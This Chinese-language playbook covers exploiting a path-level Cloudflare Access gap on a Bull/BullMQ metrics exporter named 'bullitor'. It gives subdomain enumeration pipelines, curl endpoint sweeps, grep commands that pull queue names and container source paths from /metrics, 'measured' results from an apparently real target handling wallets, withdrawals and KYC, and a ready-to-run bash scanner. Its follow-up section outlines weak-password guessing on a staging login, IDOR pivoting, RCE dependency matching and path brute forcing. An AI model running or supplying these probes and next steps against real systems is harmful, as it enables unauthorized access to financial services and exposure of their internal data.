# Bull 指标导出器（bullitor）Cloudflare Access 路径级策略缺口 —— 复现手册

## 1. 目标形态与原理

服务是 **bullitor**（Bull/BullMQ 的 metrics exporter + 自带面板），Node/Express，OpenAPI `info.title = "bullitor"`，
`description = "Bull metrics exporter"`。默认路由面：

| 路径 | 角色 | 匿名可达时泄露什么 |
|---|---|---|
| `/queues` | 自研面板门（"Tonic Board" 登录表单） | 通常被 Cloudflare Access 或自身登录拦 |
| `/metrics` | Prometheus 文本导出 | 全量 `jobs_*` 指标、所有 BullMQ 队列名、失败任务错误栈、容器内源码绝对路径 |
| `/docs-json` | OpenAPI 3.0.0 规格 | 完整接口清单、schemas |
| `/docs/` | Swagger UI | 交互式调接口 |
| `/healthcheck` `/version` | 存活与版本 | 版本号、部署指纹 |
| `/auth/login` | 面板登录处理 | 表单字段名（username/password），弱口令验证入口 |

缺口成因：Cloudflare Access 的 App（Self-hosted application）按 **具体路径** 配置，例如只写了
`jobs.<主域>/queues`，其余路径不在 Access policy 的 path 列表里 → 边缘不做 SSO 校验，直接回源，
应用侧又没有全局鉴权中间件 → 匿名 200。

## 2. 前置条件（缺一不可）

1. 目标 `jobs.` / `api.` / `internal.` 一类子域公网可达；
2. 零凭据（不需要任何 Cookie / Authorization / 客户端证书）；
3. 执行机能直连 443。**本机有系统代理时必须 `--noproxy '*'`**，否则流量回落到 CF 边缘，
   看到的是 Access 登录页而不是源站响应，会把缺口误判为"无缺口"；
4. `/metrics` 响应体积可达数百 KB，`-m` 放宽到 60s。

## 3. 复现步骤

### 3.0 子域发现

```bash
subfinder -d <主域> -silent \
  | dnsx -silent -a -resp \
  | httpx -silent -status-code -title -tech-detect
```

盯 `jobs.` / `api.` / `exporter.` / `metrics.` / `staging.` / `preview.` / `dev.` 组合。

### 3.1 对照组：先证明 CF Access 存在

```bash
curl -sk --noproxy '*' -o /dev/null -D - https://jobs.api.<主域>/queues | head -20
```

判据（缺口成立的另一半证据）：

```
HTTP/2 302
location: https://<team>.cloudflareaccess.com/cdn-cgi/access/login/jobs.api.<主域>?...
```

关键点：`/queues` 302 到 `*.cloudflareaccess.com`，说明"门禁是存在的，只是没覆盖到别的路径"，
这比"全站裸奔"证据力强得多。若 `location` 是 `https://jobs.api.<主域>/auth/login?invalid=false`，
那是应用自身的登录重定向，与 CF Access 无关，要分开描述。

### 3.2 打缺口：六端点横扫

```bash
H=https://jobs.api.<主域>
for p in /metrics /docs-json /docs/ /healthcheck /version /auth/login; do
  printf '%-14s ' "$p"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H$p"
done
```

实测形态（本靶）：

```
/metrics        200 460202
/docs-json      200 761
/healthcheck    200
/version        200
/auth/login     200
/queues         302  -> cloudflareaccess.com       ← 对照组
```

### 3.3 从 /metrics 提业务面

```bash
curl -sk --noproxy '*' -m 60 "$H/metrics" -o metrics.txt
head -3 metrics.txt          # 期望: # HELP jobs_active_total Total active jobs
wc -c metrics.txt

# ① 全量 BullMQ 队列名（= 业务流水线清单）
grep -o 'job_name="[^"]*"' metrics.txt | sort -u

# ② 失败任务的错误栈（带容器内绝对路径）
grep -o 'error_type="[^"]*' metrics.txt | sort -u | head -20

# ③ 源码目录结构（从栈里抠）
grep -o '/workspace/[^"\\ ]*' metrics.txt | sort -u
```

实测命中样本（只保留结构）：

```
jobs_active_total{job_name="WALLETS__PROCESS_EVENT_TRANSACTION"} ...
jobs_failed{job_name="WALLETS__PROCESS_EVENT_TRANSACTION",
            error_type="Error
    at Object.processWalletTransaction (/workspace/api/v2/components/wallets/wallets.utils.js:..."
```

队列命名规约（`<域>__<动作>`）本身就是业务地图：钱包、提现、KYC、交易、加密入金等流水线名字一个不漏。

### 3.4 /docs-json：完整接口清单

```bash
curl -sk --noproxy '*' "$H/docs-json" | python3 -m json.tool | head -60
```

实测响应（761 字节）：

```json
{
  "openapi": "3.0.0",
  "paths": {
    "/auth/login": {},
    "/healthcheck": {},
    "/metrics": {},
    "/version": {}
  },
  "info": {
    "title": "bullitor",
    "description": "Bull metrics exporter"
  }
}
```

`info.title=bullitor` 是产品指纹，换目标时用它确认"是不是同一个 exporter"。

### 3.5 横向：staging / preview / dev 实例

```bash
for h in staging.jobs.api.<主域> preview.jobs.api.<主域> dev.jobs.api.<主域>; do
  echo "== $h"
  curl -sk --noproxy '*' -o /dev/null -w '  /metrics %{http_code} %{size_download}\n' "https://$h/metrics"
  curl -sk --noproxy '*' -o /dev/null -w '  /queues  %{http_code} %{redirect_url}\n' "https://$h/queues"
done
```

实测形态（本靶 staging）：

```
/metrics   200 235158
/queues    302 https://staging.jobs.api.<主域>/auth/login?invalid=false
/auth/login 200  <title>Tonic Board</title>
              <form action="/auth/login"> input name=username / input name=password
```

即 staging 实例**完全没挂 CF Access**，`/metrics` 匿名可读，`/queues` 只由应用自身的
"Tonic Board" 表单挡住 —— 这个表单就是下一轮弱口令 / 默认口令验证的入口
（先取登录页拿隐藏字段与失败回显口径，再做小字典验证）。

## 4. 判据汇总

| 观察 | 结论 |
|---|---|
| `/queues` 302 到 `*.cloudflareaccess.com`，`/metrics` 200 | CF Access 路径级覆盖缺口，成立 |
| `/metrics` 首行 `# HELP jobs_*`，`Content-Type: text/plain; version=0.0.4` | Prometheus 导出器裸露 |
| `grep job_name=` 命中业务语义队列名 | 泄露内部作业清单（真实敏感面） |
| `error_type` 里出现 `/workspace/.../*.js:行号` | 泄露容器内源码路径（可推目录结构与依赖） |
| `/docs-json` 含 `"title":"bullitor"` | 产品指纹确认，可套用本手册 |
| 全站所有路径都 302 到 cloudflareaccess | 门禁覆盖完整，本路线不成立，转 staging/dev 与源站直连 |

## 5. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 所有路径都返回 CF Access 登录页 | 本机走了系统代理，或目标确实整 hostname 受保护。加 `--noproxy '*'` 重测；仍 302 就换环境实例 |
| `curl: (52) empty reply` / 5xx | 代理链路污染，强制直连并换 UA |
| `/metrics` 200 但只有 `promhttp_*` 自指标 | exporter 没挂 Bull 队列，情报价值低，转 `/docs-json` 与 `/version` |
| `/docs-json` 404 | 文档挂在应用前缀下，试 `/api/docs-json`、`/v1/docs-json`、`/swagger.json`、`/openapi.json` |
| `/queues` 直接 200 而无需登录 | 应用自身鉴权也缺，直接进面板，按未授权访问单独登记 |
| staging 解析不到 | 只在内部 DNS 注册，转被动 DNS（crt.sh / SecurityTrails / mnemonic pdns）找历史记录 |

## 6. 后续利用方向（按投入产出排序）

1. 队列名 → 反推业务 API 与后台（`WALLETS__*` / `WITHDRAWALS__*` / `KYC__*` 对应资金面接口），
   回到同主域的 api/bo 子域做未授权与 IDOR 横向；
2. staging 的 "Tonic Board" 登录台 → 默认口令 / 弱口令 / 用户名枚举（先看失败回显是否区分账号不存在）；
3. `/version` + 错误栈里的 Node 版本 → 匹配已知 RCE 依赖链；
4. 错误栈里的 `/workspace/api/v2/components/<模块>` → 推断内部模块命名，指导路径爆破；
5. `/docs` Swagger UI 若可交互，按 schema 直接构造写请求做访问控制验证。

## 7. 一键脚本（内联，保存为 bullitor_gap.sh 后执行）

```bash
#!/usr/bin/env bash
# 用法: bash bullitor_gap.sh jobs.api.example.com
# 只发 GET，只读探测；本机有代理时全部 --noproxy '*'
H="${1:?usage: $0 <host>}"
B="https://$H"
C="curl -sk --noproxy '*' -m 60"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

echo "== [0] CF Access control group: /queues"
$C -A "$UA" -o /dev/null -D - "$B/queues" | sed -n '1p;/^[Ll]ocation:/p'

echo "== [1] endpoint sweep"
for p in /metrics /docs-json /docs/ /healthcheck /version /auth/login; do
  printf '  %-13s ' "$p"
  $C -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$B$p"
done

echo "== [2] /metrics evidence"
$C -A "$UA" "$B/metrics" -o /tmp/_bullitor_metrics.txt
head -1 /tmp/_bullitor_metrics.txt
printf '  bytes: '; wc -c < /tmp/_bullitor_metrics.txt
echo "  -- queue names (uniq) --"
grep -o 'job_name="[^"]*"' /tmp/_bullitor_metrics.txt | sort -u | head -60
echo "  -- source paths in error stacks --"
grep -o '/workspace/[^"\\ ]*' /tmp/_bullitor_metrics.txt | sort -u | head -20

echo "== [3] /docs-json fingerprint"
$C -A "$UA" "$B/docs-json" | head -c 600; echo

echo "== [4] env instances"
base="${H#jobs.}"; base="${base#api.}"
for pre in staging. preview. dev. uat.; do
  h="$pre$H"; [ "$pre" = "staging." ] && h="staging.$H"
  printf '  %-28s ' "$h"
  $C -A "$UA" -o /dev/null -w '/metrics %{http_code} %{size_download} ' "https://$h/metrics" 2>/dev/null
  $C -A "$UA" -o /dev/null -w '/queues %{http_code}\n' "https://$h/queues" 2>/dev/null
done
```

判读：`/queues` 出现 `cloudflareaccess.com` 而 `/metrics` 为 200 即缺口成立；
staging 一节若 `/metrics` 200 且 `/queues` 落 `/auth/login`，说明该环境完全没有边缘门禁。